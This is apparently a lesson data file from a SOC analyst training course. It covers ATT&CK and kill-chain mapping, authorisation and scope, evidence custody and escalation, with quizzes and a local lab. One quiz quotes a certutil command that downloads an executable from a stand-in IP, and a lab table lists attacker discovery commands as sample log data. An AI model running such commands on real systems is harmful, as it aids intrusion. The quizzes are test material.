/* Lap: How attacks unfold, and the rules (s1). Security track. Rich format. */
window.PIT_NEW=window.PIT_NEW||[];
window.PIT_NEW.push({
id:"s1",track:"sec",name:"How attacks unfold, and the rules",
goal:"Map an incident to MITRE ATT&CK and the kill chain, and work inside the law: authorised targets only, chain of custody, personal data handled properly, and escalation at the right moment.",
res:[["MITRE ATT&CK Enterprise matrix","https://attack.mitre.org/matrices/enterprise/"],["ATT&CK Navigator (browser version)","https://mitre-attack.github.io/attack-navigator/"],["Lockheed Martin Cyber Kill Chain","https://www.lockheedmartin.com/en-us/capabilities/cyber/cyber-kill-chain.html"],["NIST SP 800-61 Rev. 3: incident response recommendations","https://csrc.nist.gov/pubs/sp/800/61/r3/final"],["NIST SP 800-86: integrating forensic techniques into incident response","https://csrc.nist.gov/pubs/sp/800/86/final"],["RFC 3227: guidelines for evidence collection and archiving","https://www.rfc-editor.org/rfc/rfc3227"],["CERT-In (Indian Computer Emergency Response Team)","https://www.cert-in.org.in/"],["Videos: MITRE ATT&CK for SOC analysts","https://www.youtube.com/results?search_query=mitre+attack+framework+soc+analyst+explained"]],
work:"With your manager's OK, read your company's incident response policy (or ask the security team if one exists). Find three answers: who you escalate a suspected incident to, who decides whether to notify a regulator, and how long logs are kept. Write them on one page. Do not test, scan or probe anything at work as part of this lap.",
cards:[
{id:"s1c1",hat:"s",t:"How an intrusion unfolds: kill chain and ATT&CK tactics",
 pred:"An attacker logs in to a company VPN with a stolen password and, a week later, encrypts the file servers. List the steps you think happened in between, in order.",
 basics:`<p>Attacks are not one event. They are a <b>sequence of steps</b>, and each step leaves traces you can detect. Two common ways to name the steps:</p><ul><li><b>Cyber Kill Chain</b> (Lockheed Martin, 2011): 7 phases from reconnaissance to "actions on objectives". Good for explaining an attack to managers.</li><li><b>MITRE ATT&CK</b>: a free, public catalogue of real attacker behaviour, grouped into <b>tactics</b> (the goal, e.g. Persistence) and <b>techniques</b> (how, e.g. T1053 Scheduled Task/Job). Good for detection work. Almost every SOC tool and job ad uses it.</li></ul>`,
 why:`<p><b>Colonial Pipeline, May 2021.</b> The largest fuel pipeline on the US East Coast shut down for several days. In June 2021 its CEO told the US Senate that attackers got in through a legacy VPN account that did not have multi-factor authentication, using a password that was valid. The DarkSide ransomware group stole data and encrypted IT systems; the company paid a ransom of about 75 bitcoin (around 4.4 million US dollars at the time), part of which the US Department of Justice later recovered.</p><p>Laid out as steps: <b>initial access</b> with a valid account over an external remote service, then <b>discovery</b> and <b>lateral movement</b> inside, <b>collection and exfiltration</b> of data, and finally <b>impact</b> (encryption). Every step between the VPN login and the encryption was a chance to detect and stop it. A SOC that thinks in steps asks "what came before this alert, and what comes next?"</p>`,
 how:`<p><b>The kill chain</b> (7 phases): Reconnaissance, Weaponisation, Delivery, Exploitation, Installation, Command and Control (C2), Actions on Objectives. It describes an attack from outside to inside. It fits malware-delivery attacks best and fits insider or cloud attacks poorly.</p>
<p><b>ATT&CK Enterprise</b> has 14 tactics, in rough attack order:</p>
<table><tbody>
<tr><td>Reconnaissance, Resource Development</td><td>Before touching you: scanning, buying domains, building infrastructure</td></tr>
<tr><td>Initial Access</td><td>Phishing (T1566), Valid Accounts (T1078), Exploit Public-Facing Application (T1190), External Remote Services (T1133)</td></tr>
<tr><td>Execution, Persistence, Privilege Escalation, Defense Evasion</td><td>Run code, survive reboots, gain admin, hide</td></tr>
<tr><td>Credential Access, Discovery, Lateral Movement</td><td>Steal passwords, map the network, move host to host</td></tr>
<tr><td>Collection, Command and Control, Exfiltration</td><td>Gather data, talk to attacker servers, send data out</td></tr>
<tr><td>Impact</td><td>Encrypt (T1486), wipe, disrupt</td></tr>
</tbody></table>
<p>Techniques have IDs like <b>T1059</b> (Command and Scripting Interpreter); sub-techniques add a suffix, <b>T1059.001</b> = PowerShell. Each technique page lists real groups and malware that used it, the <b>data sources</b> that can detect it, and mitigations.</p>
<p>Attacks are not strictly linear. Attackers loop: discovery, lateral movement, more discovery. ATT&CK is a vocabulary, not a fixed order.</p>`,
 code:[{t:"Look up techniques from the command line (ATT&CK data is public STIX JSON)",src:`# download the Enterprise ATT&CK dataset once (about 40 MB)
curl -sL -o enterprise-attack.json https://raw.githubusercontent.com/mitre-attack/attack-stix-data/master/enterprise-attack/enterprise-attack.json
# find a technique by ID and print its name and tactics
jq -r '.objects[] | select(.type=="attack-pattern" and (.external_references[0].external_id=="T1078"))
  | .name + "  tactics: " + ([.kill_chain_phases[].phase_name] | join(","))' enterprise-attack.json
# list every sub-technique of T1059
jq -r '.objects[] | select(.type=="attack-pattern") | .external_references[0].external_id + " " + .name' enterprise-attack.json \\
  | grep -E '^T1059\\.' | sort`,note:"The same data drives the Navigator and most SIEM ATT&CK dashboards. Revoked or deprecated techniques are still in the file, so check the revoked and x_mitre_deprecated fields in real tooling."}],
 breaks:[
 ["Analyst treats a single alert as the whole incident","Thinking in events, not sequences","Ask what tactic the alert is, then look for the tactics before and after it in the same time window and on the same user or host"],
 ["Kill chain does not fit the case","Insider misuse or cloud-console attacks skip delivery and exploitation","Use ATT&CK tactics instead; the kill chain is for explaining, ATT&CK for mapping"],
 ["Team argues whether an event is Persistence or Privilege Escalation","Some techniques sit under several tactics (e.g. T1078 Valid Accounts is under four)","Choose the tactic by the attacker's goal at that moment, and write the reason"],
 ["ATT&CK coverage map shows all green, yet attacks are missed","Coverage was marked per technique without testing","Mark a technique covered only after a detection fired on a recorded or simulated attack (later laps)"]],
 prod:`<p>SOCs tag every detection rule and every incident with ATT&CK technique IDs. That lets them report coverage ("we detect 3 of 9 credential-access techniques we care about"), compare against threat reports, and plan new detections. Vendors (Microsoft Defender, CrowdStrike, Elastic, Wazuh, Splunk) show ATT&CK tags on alerts by default.</p><p>Trade-off: ATT&CK is large (hundreds of techniques). Mature teams pick the 20 to 40 techniques most used against their industry, using threat reports, rather than chasing full coverage.</p>`,
 apply:`<p>Write the Colonial Pipeline attack as a table: step, ATT&CK tactic, technique ID, and one piece of evidence a SOC could have seen at that step (for example "VPN login for a dormant account from a new country"). Use only facts from public reporting; mark guesses as guesses.</p>`,
 quiz:[{q:"An alert says 'new scheduled task created that runs a script from a temp folder every hour'. Which ATT&CK tactic is this most likely?",o:["Initial Access","Persistence","Exfiltration","Reconnaissance"],a:1,w:"A recurring task is how attackers survive reboots and logouts: Persistence (T1053 Scheduled Task/Job)."},
  {q:"What does T1059.001 mean?",o:["A tactic","Sub-technique 001 (PowerShell) of technique T1059 (Command and Scripting Interpreter)","A CVE number","A malware family"],a:1,w:"T-numbers are techniques; the suffix is a sub-technique. Tactics have TA-numbers (e.g. TA0003 Persistence)."},
  {q:"Attackers log in with a real employee's stolen password over the VPN. Which technique fits best?",o:["T1190 Exploit Public-Facing Application","T1078 Valid Accounts (with T1133 External Remote Services)","T1486 Data Encrypted for Impact","T1566 Phishing"],a:1,w:"No exploit was needed: a valid credential used over a remote-access service. Phishing may be how the password was stolen, but the login itself is Valid Accounts."}],
 watch:"mitre attack framework explained tactics techniques soc"},

{id:"s1c2",hat:"s",t:"Mapping a real incident to ATT&CK, with evidence",
 pred:"A report says 'the attacker moved laterally using stolen credentials'. Is that enough to tag a technique ID? What would you want to see first?",
 basics:`<p><b>Mapping</b> means tagging each observed attacker action with the ATT&CK technique that describes it, and keeping the evidence next to the tag. The point is to make incidents comparable and to find gaps in detection. A mapping without evidence is a guess.</p>`,
 why:`<p><b>Target, 2013.</b> In March 2014 the US Senate Commerce Committee majority staff published "A 'Kill Chain' Analysis of the 2013 Target Data Breach". It describes, from public reporting, how attackers used credentials stolen from a third-party HVAC vendor to get into Target's network, moved to point-of-sale systems, installed card-scraping malware, and sent stolen data out through internal staging servers. About 40 million payment cards were affected.</p><p>The report's main lesson for analysts: there were several points where the attack could have been stopped, including security alerts that fired but were not acted on. Mapping each step to a technique, and asking "did we have a detection for this step?", is how a SOC turns one breach into a list of fixes.</p>`,
 how:`<p><b>A mapping workflow that holds up in review:</b></p>
<ol><li><b>Extract behaviours</b>, not nouns. "PowerShell" is a tool; "PowerShell downloaded and ran a script from the internet" is a behaviour.</li>
<li><b>Find the tactic</b> (the goal at that moment), then search ATT&CK for the technique. Use the most specific sub-technique the evidence supports, and no more specific.</li>
<li><b>Attach evidence</b>: the log line, event ID, timestamp, host and user.</li>
<li><b>Mark confidence</b>: observed (we have the log), inferred (logical but not logged), or reported (from a vendor report).</li></ol>
<p><b>Example from a lab case:</b></p>
<table><tbody>
<tr><td>09:02 4625 x 340 against 60 accounts, one source IP</td><td>Credential Access, T1110.003 Password Spraying</td><td>observed</td></tr>
<tr><td>09:14 4624 type 10 (RDP) for user j.rao from that IP</td><td>Initial Access / Lateral Movement, T1078 + T1021.001 RDP</td><td>observed</td></tr>
<tr><td>09:20 4688 whoami /groups; net group "domain admins" /domain</td><td>Discovery, T1033, T1069.002</td><td>observed</td></tr>
<tr><td>09:31 new service installed (7045) running a binary from C:\\Users\\Public</td><td>Persistence, T1543.003 Windows Service</td><td>observed</td></tr>
</tbody></table>
<p><b>Navigator layers</b>: the ATT&CK Navigator saves a "layer" as JSON with a score and comment per technique. Teams keep one layer per incident and one for detection coverage, then compare them.</p>`,
 code:[{t:"A minimal Navigator layer for an incident (save as incident-layer.json, open it in the Navigator)",src:`{
  "name": "LAB-2026-001 password spray to service persistence",
  "versions": { "layer": "4.5", "navigator": "5.1.0" },
  "domain": "enterprise-attack",
  "techniques": [
    { "techniqueID": "T1110.003", "score": 1, "comment": "observed: 340 x 4625, 60 users, 1 src IP, 09:02-09:12" },
    { "techniqueID": "T1078",     "score": 1, "comment": "observed: 4624 type 10 j.rao 09:14" },
    { "techniqueID": "T1021.001", "score": 1, "comment": "observed: same logon, RDP" },
    { "techniqueID": "T1543.003", "score": 1, "comment": "observed: 7045 svc 'UpdSvc' C:\\\\Users\\\\Public\\\\u.exe 09:31" }
  ],
  "gradient": { "colors": ["#ffffff", "#e06666"], "minValue": 0, "maxValue": 1 }
}`,note:"The version numbers must match what your Navigator accepts; if import fails, create an empty layer in the Navigator, export it, and copy its versions block."},
 {t:"Pull technique IDs out of a threat report you saved as text",src:`grep -oE 'T1[0-9]{3}(\\.[0-9]{3})?' report.txt | sort | uniq -c | sort -rn`,note:"Useful for a first pass. Always read the sentence around each ID: reports sometimes list techniques the attacker did not use in this case."}],
 breaks:[
 ["Every step tagged T1059","Mapping the tool (PowerShell, cmd) instead of the purpose","Ask why the command ran: download (T1105), discovery (T1087), persistence (T1547). T1059 only says a shell was used"],
 ["Mapping too specific for the evidence","Choosing a sub-technique the logs don't prove","Drop to the parent technique and mark confidence 'inferred'"],
 ["Different analysts map the same case differently","No shared rules","Agree a short mapping guide: behaviour first, one tactic per row, evidence required"],
 ["Layer won't import into the Navigator","Wrong layer or Navigator version, or invalid JSON","Validate with <code>jq . incident-layer.json</code>; copy the versions block from a freshly exported layer"]],
 prod:`<p>CISA's joint advisories (#StopRansomware and others) end with an ATT&CK table, and MITRE's own "Best Practices for MITRE ATT&CK Mapping" guide (published with CISA) describes the behaviour-first method above. Detection engineers use mapped incidents to decide which rule to write next; managers use coverage layers in budget discussions.</p><p>Trade-off: mapping takes time. In a live incident, map roughly and keep moving; do the careful mapping in the post-incident review.</p>`,
 apply:`<p>Pick one CISA #StopRansomware advisory. Ignore its ATT&CK table at first. From the narrative only, map 8 behaviours yourself. Then compare with the advisory's table and write down every disagreement and who you think is right.</p>`,
 quiz:[{q:"A log shows 'certutil.exe -urlcache -f http://203.0.113.9/a.exe a.exe'. Which mapping fits the behaviour best?",o:["T1059 Command and Scripting Interpreter only","T1105 Ingress Tool Transfer (download of a tool), using a signed Windows binary","T1486 Data Encrypted for Impact","T1566 Phishing"],a:1,w:"The purpose is downloading a file. Note certutil as a living-off-the-land binary, but map the behaviour."},
  {q:"You suspect lateral movement over SMB but have no logs from the target host. How should you record it?",o:["T1021.002 observed","T1021.002 inferred, with what evidence suggests it and what is missing","Don't record it","T1078 observed"],a:1,w:"Record it with honest confidence and a note of the gap. Missing logs are themselves a finding."},
  {q:"What is the main point of keeping an ATT&CK layer per incident?",o:["To make reports colourful","To compare what attackers did against what you can detect and find gaps","To satisfy MITRE","To replace the incident report"],a:1,w:"The layer is a structured list of behaviours you can compare with your detection coverage layer."}],
 watch:"mitre attack mapping incident report navigator layer tutorial"},

{id:"s1c3",hat:"s",t:"The rules: authorisation, law and scope",
 pred:"A friend asks you to 'quickly check' whether their company's website is vulnerable, and says their boss won't mind. What, exactly, would you need before running even a port scan?",
 basics:`<p>In security work, <b>the same command can be a job or a crime</b>. The difference is <b>written authorisation</b> from someone who has the right to give it, for a defined <b>scope</b> (which systems, which tests, which dates). Without it, scanning or logging in to systems that are not yours can break the law, even if you mean well and cause no harm.</p>`,
 why:`<p><b>Iowa, September 2019.</b> Two penetration testers from the firm Coalfire were arrested inside the Dallas County Courthouse at night while doing a physical security test. They had a contract with the state judicial branch, but the county owned the building and its sheriff had not agreed. They spent a night in jail and faced charges that were later dropped. The state judicial branch later published an independent review of the contract. The lesson every security team took: <b>check who actually owns each target</b>, get it in writing, and carry the authorisation letter.</p><p>Laws that apply (examples, not legal advice): in India the <b>Information Technology Act, 2000</b> (sections 43 and 66 cover unauthorised access and damage); in the US the <b>Computer Fraud and Abuse Act</b>; in the UK the <b>Computer Misuse Act 1990</b>.</p>`,
 how:`<p><b>What "authorised" means in practice:</b></p>
<ul><li><b>Who signs</b>: the owner of the systems, or someone with delegated authority. A colleague, a friend or a customer's junior IT person cannot authorise testing on assets they don't own. Cloud and hosting providers have their own rules (AWS, Azure and GCP publish penetration-testing policies).</li>
<li><b>Scope</b>: exact IPs, domains, applications, accounts; what is out of scope; allowed techniques (no denial of service, no social engineering unless stated); dates and hours.</li>
<li><b>Rules of engagement</b>: emergency contact, what to do if you find real attacker activity or personal data, how findings are stored and handed over.</li></ul>
<p><b>For a SOC analyst</b> the same principle applies inside your own employer: you investigate what your role and the policy allow. Reading a colleague's mailbox "because it looked odd", or running a scanner from your laptop without a change ticket, is outside your authority even if you have the technical access.</p>
<p><b>In this course</b>, every lab attacks only machines you started on your own computer. That is why the labs run locally.</p>`,
 code:[{t:"A one-page authorisation checklist (keep it with every test)",src:`TEST AUTHORISATION  (fill in before any scan, test or exercise)
Owner of the systems ........ name, role, organisation
Authority to sign ........... why this person can authorise (owner / delegated in writing by ...)
In scope .................... 10.20.0.0/24, app.lab.example, accounts test1-test5
Out of scope ................ production DB, third-party SaaS, any physical access
Allowed techniques .......... port scan, authenticated vuln scan; NO DoS, NO phishing
Window ...................... 2026-12-28 10:00 to 18:00 IST
Emergency stop contact ...... name, phone
If real attacker activity or personal data is found ... stop, call contact, do not copy data
Signed / date ............... ...........................`,note:"Real engagements use a contract and statement of work reviewed by legal. This checklist is the minimum you should be able to answer yourself."}],
 breaks:[
 ["Scan approved by someone who doesn't own the target","Authority not checked (shared hosting, a vendor's cloud, a parent company)","Ask 'who owns this IP or domain?'; check WHOIS/RDAP and contracts; get the owner's signature"],
 ["Test drifts outside scope","A new host or subdomain looked interesting","Stop. Ask for a written scope change before touching it"],
 ["Analyst browses a user's private data during an investigation","Curiosity, unclear policy","Collect only what the case needs; log every access; follow the investigation policy and involve HR/legal for insider cases"],
 ["'I was only checking' after an unrequested scan","Good intent mistaken for permission","Intent is not authorisation. Report suspected weaknesses through the owner's disclosure channel (security.txt, bug bounty) without testing further"]],
 prod:`<p>Professional teams store signed scope documents with every engagement, keep scanner source IPs on an allow-list known to the target's SOC, and notify the SOC before a test so alerts aren't treated as a real attack (or deliberately don't, in a red-team exercise approved by leadership). Many companies publish a <b>security.txt</b> file (RFC 9116) and a vulnerability disclosure policy that says what testing is allowed.</p><p>For your career: interviewers for SOC roles often ask an ethics question ("you find a colleague's password in a log; what do you do?"). The expected answer is: limit exposure, report through the process, don't use it.</p>`,
 apply:`<p>Fill in the authorisation checklist for this course's own lab (your laptop, the lab containers and VMs). Then write three sentences on why you may not run the same lab tools against your employer's network without a ticket, even though you have access to it.</p>`,
 quiz:[{q:"A customer's IT intern emails 'go ahead and scan our servers'. The servers are hosted by a cloud provider and owned by the customer. Is that enough?",o:["Yes, an email is written permission","No: confirm the person has authority from the owner, define scope in writing, and check the cloud provider's testing policy","Yes if you scan slowly","Only for port scans"],a:1,w:"Written permission must come from someone with authority over the asset, with a defined scope, and the hosting provider's rules apply."},
  {q:"During an authorised test you find a database full of customer personal data. What do you do?",o:["Download it to prove the finding","Stop, record the minimum evidence (e.g. table names, row count), and contact the emergency contact per the rules of engagement","Ignore it","Post it in the team chat"],a:1,w:"Minimise exposure to personal data and follow the agreed procedure."},
  {q:"Why do this course's labs run only on your own machine?",o:["They are faster","Attacking or scanning systems you don't own or aren't authorised to test can be illegal","Cloud labs are not allowed","To save bandwidth"],a:1,w:"Local labs keep every target yours, so every test is authorised by definition."}],
 watch:"penetration testing scope rules of engagement authorization coalfire iowa"},

{id:"s1c4",hat:"s",t:"Evidence, personal data and when to escalate",
 pred:"You find a suspicious file on a server. You copy it to your laptop to look at it. List everything that could go wrong with that, legally and technically.",
 basics:`<p><b>Evidence</b> is anything that shows what happened: logs, files, memory, screenshots. <b>Chain of custody</b> is the written record of who collected it, when, how, and every hand it passed through, with a <b>hash</b> (a fingerprint like SHA-256) proving it never changed. <b>Escalation</b> means handing a case to someone with more authority (a senior analyst, the incident manager, legal) when it goes beyond what you may decide.</p>`,
 why:`<p><b>India, April 2022.</b> CERT-In issued directions under section 70B(6) of the IT Act requiring covered organisations to <b>report specified cyber incidents to CERT-In within 6 hours</b> of noticing them, and to <b>keep ICT system logs for 180 days</b> (stored in India). That makes evidence handling and fast escalation a legal duty, not just good practice: an analyst who sits on a confirmed incident for a day can put the company out of compliance.</p><p>India's <b>Digital Personal Data Protection Act, 2023</b> adds duties around personal data breaches; its rules set the details. Elsewhere, the EU GDPR requires notifying the regulator of a personal data breach within 72 hours where required. A tier-1 analyst does not decide any of this, but must <b>recognise when a case may trigger it</b> and escalate quickly.</p>`,
 how:`<p><b>Collect in order of volatility</b> (RFC 3227): things that disappear first are collected first. CPU and memory, then network connections and running processes, then temporary files, then disk, then remote logs and backups.</p>
<p><b>Preserve, don't modify:</b> work on copies; hash the original at collection (<code>sha256sum</code>); record the hash; re-hash before analysis. Copying a file with normal tools can change timestamps on the source, so note what you did. On live systems, every command changes something: write down each command and time.</p>
<p><b>Chain of custody record</b>: item ID, description, source host, collected by, date/time with time zone, method, SHA-256, storage location, then each transfer (from, to, time, reason).</p>
<p><b>Personal data</b>: logs contain names, emails, IPs, sometimes passwords typed into the wrong field. Collect what the case needs, restrict access, don't paste it into public tools or chat, and delete working copies when the case closes per retention policy.</p>
<p><b>Escalate when</b> any of these is true: confirmed compromise of a host or account; privileged accounts involved; personal or payment data may be exposed; ransomware or destructive activity; an insider may be involved (HR and legal); the attacker may still be active; or you are unsure and the clock matters. Escalating a false alarm costs minutes; sitting on a real incident costs far more.</p>`,
 code:[{t:"Collect and hash evidence with a custody log (Linux)",src:`CASE=LAB-2026-001; ITEM=E01; mkdir -p ~/cases/$CASE && cd ~/cases/$CASE
# copy, preserving timestamps where possible, then hash both sides
sudo cp --preserve=timestamps /srv/app/uploads/inv.php ./$ITEM-inv.php
sha256sum /srv/app/uploads/inv.php ./$ITEM-inv.php
# append a custody line (UTC, who, what, hash)
printf '%s,%s,%s,%s,%s,%s\\n' "$ITEM" "$(date -u +%FT%TZ)" "$(whoami)@$(hostname)" \\
  "/srv/app/uploads/inv.php" "cp --preserve=timestamps" "$(sha256sum ./$ITEM-inv.php | cut -d' ' -f1)" >> custody.csv
# later: prove nothing changed
sha256sum -c <(awk -F, '{print $6"  ./"$1"-inv.php"}' custody.csv)`,note:"Record time in UTC and say so. Mixed time zones are the most common timeline mistake in incident reports."},
 {t:"Volatile data first, before anyone reboots the box",src:`date -u; uptime
ss -tnp                       # live network connections with processes
ps auxf                       # process tree
ls -l /proc/*/exe 2>/dev/null | grep deleted    # programs running from deleted files
last -Fw | head -20           # recent logins
# save it all with a timestamp, then hash the file
{ date -u; ss -tnp; ps auxf; } > volatile-$(date -u +%FT%H%MZ).txt 2>&1`,note:"In a real incident a responder would also capture memory with a dedicated tool. The point here is order: volatile data before disk, before reboot."}],
 breaks:[
 ["Evidence challenged: 'how do you know it wasn't changed?'","No hash at collection, or no custody record","Hash at collection and before analysis; keep the custody log with every transfer"],
 ["Timeline doesn't line up","Mixed time zones or clock drift between systems","Normalise to UTC; record each host's clock offset (check NTP status)"],
 ["Helpful admin reboots the compromised server","No containment plan; volatile evidence lost","Escalate early; agree isolation (network) rather than power-off unless destruction is ongoing"],
 ["Personal data from a case shows up in a ticket or chat","Pasting raw logs everywhere","Redact or reference evidence by ID; keep raw data in the restricted case store"],
 ["Analyst waits for certainty before escalating","Fear of a false alarm","Use the escalation triggers; reporting clocks (6 hours for CERT-In) start when the organisation becomes aware"]],
 prod:`<p>SOCs run cases in a ticketing or case tool (TheHive, DFIR-IRIS, ServiceNow, Jira) where each artefact gets an ID and hash, and access is logged. Incident response plans (NIST SP 800-61) define severity levels and who must be told at each one: the incident manager, legal, privacy officer, communications, and the regulator where required.</p><p>Trade-off: full forensic rigour (write blockers, imaging, sealed bags) is for cases likely to reach court or law enforcement. Most SOC cases need lighter but still honest handling: hashes, a log of actions, and UTC times.</p>`,
 apply:`<p>Using the lab's case pack, collect three evidence files, hash them, fill a custody.csv, then simulate a transfer to a colleague (a second folder) and prove with <code>sha256sum -c</code> that nothing changed. Write a 5-line escalation message for the case as if to an incident manager.</p>`,
 quiz:[{q:"Which should you collect first on a live, compromised Linux server?",o:["A full disk image","Running processes and network connections","Last month's backups","The web server's config file"],a:1,w:"Order of volatility: memory, processes and connections disappear first."},
  {q:"You confirm an attacker accessed a database containing customer personal data. You are a tier-1 analyst. What now?",o:["Keep investigating quietly until you are sure of everything","Escalate immediately to the incident manager per the plan, with evidence so far","Email the customers","Delete the attacker's account and close the ticket"],a:1,w:"Personal data exposure can trigger legal reporting deadlines. Notification decisions belong to the incident manager, legal and privacy staff, not tier 1."},
  {q:"Why record a SHA-256 hash when collecting a file?",o:["To compress it","To prove later that the file analysed is identical to the file collected","To encrypt it","To identify the attacker"],a:1,w:"Any change to the file changes the hash, so matching hashes show integrity across the chain of custody."}],
 watch:"chain of custody digital evidence order of volatility incident response"}
],
lab:{t:"Map a simulated intrusion, preserve the evidence, write the escalation",where:"~/pitstop-labs/sec/s1",
 pred:"Before opening the case pack: how many distinct ATT&CK tactics do you expect in a two-hour intrusion that starts with a password spray and ends with data being copied out? Write your guess and the tactics.",
 setupNote:`<p>Light lab, runs on 8 GB RAM with Docker. <b>up.sh</b> starts two containers: <b>navigator</b> (the MITRE ATT&CK Navigator web app, built from MITRE's public repo, on <code>http://localhost:4200</code>) and <b>casebox</b> (a small Linux container with jq, sha256sum and the case pack mounted at <code>/case</code>). The case pack is a fictional company's log extracts (Windows Security events as JSON, VPN logs, a proxy log and a file-server audit log) covering one simulated intrusion, plus three "evidence" files. Nothing connects outside your machine. <b>check.sh</b> validates your Navigator layer (required technique IDs present, each with a comment), your custody.csv hashes against the evidence files, and that escalation.md exists with the required headings.</p>`,
 setup:`cd ~/pitstop-labs/sec/s1 && ./up.sh
# then open http://localhost:4200 for the Navigator
# and get a shell in the case container:
docker compose exec casebox bash
ls /case            # logs/, evidence/, README.txt`,
 steps:[
 {s:"Read /case/README.txt and skim every log. Build a timeline (UTC) of attacker actions in timeline.csv: time, host, user, action, source log line.",ok:"At least 12 timeline rows, sorted by UTC time, each pointing to a real log line.",h:["The VPN log is in IST (UTC+5:30); the Windows events are UTC. Convert before sorting.","<code>jq -r '.[] | [.TimeCreated,.EventID,.TargetUserName,.IpAddress] | @tsv' logs/security.json | sort</code>"]},
 {s:"Map each timeline row to an ATT&CK tactic and technique, with confidence (observed / inferred). Add a mapping column to timeline.csv.",ok:"Every row has a technique ID and a confidence value; no row is tagged only T1059.",h:["Map the behaviour, not the tool.","Use the parent technique when the evidence doesn't prove the sub-technique."]},
 {s:"Build a Navigator layer for the incident (score 1 per observed technique, comment with time and evidence) and export it to /case/out/incident-layer.json.",ok:"The layer opens in the Navigator and shows the techniques you mapped.",h:["Create a new layer for Enterprise, select techniques, set score and comment, then use 'download layer as JSON'.","Copy the file into the lab's out/ folder, which is mounted in casebox."]},
 {s:"Preserve the three files in /case/evidence: copy to /case/out/evidence/, hash, and write /case/out/custody.csv. Simulate one hand-off and verify with sha256sum -c.",ok:"custody.csv has one row per item and a transfer row; sha256sum -c reports OK for all three.",h:["Use the custody line format from card 4.","Record UTC times."]},
 {s:"Write /case/out/escalation.md: what happened, what is confirmed vs suspected, affected users and hosts, whether personal data may be involved, what you recommend now, and who should be told. Then run ./check.sh.",ok:"./check.sh passes all checks (layer, custody hashes, escalation headings).",h:["Keep it under one page. Verdict first.","Say which legal or reporting questions you are raising, not answering."]}
 ],
 accept:["timeline.csv with ATT&CK mapping and confidence per row","incident-layer.json that imports into the Navigator","custody.csv whose hashes verify","escalation.md a manager could act on in five minutes","./check.sh passing"],
 stretch:"Take one CISA #StopRansomware advisory, build a layer from its ATT&CK table, and overlay it on your incident layer in the Navigator (layer operations: score = a + b). Which techniques appear in both?",
 done:"Paste your timeline's first five rows, the list of technique IDs you mapped, and your escalation summary."},
boss:["From memory, list the 14 ATT&CK Enterprise tactics in rough order and give one technique ID for any five of them.","Explain what makes a test authorised, using a case where it went wrong, and what you would do if asked to scan something outside scope.","You find evidence that customer data was copied out. Walk through your next 30 minutes: what you preserve, how, who you tell, and what you must not do."]
});
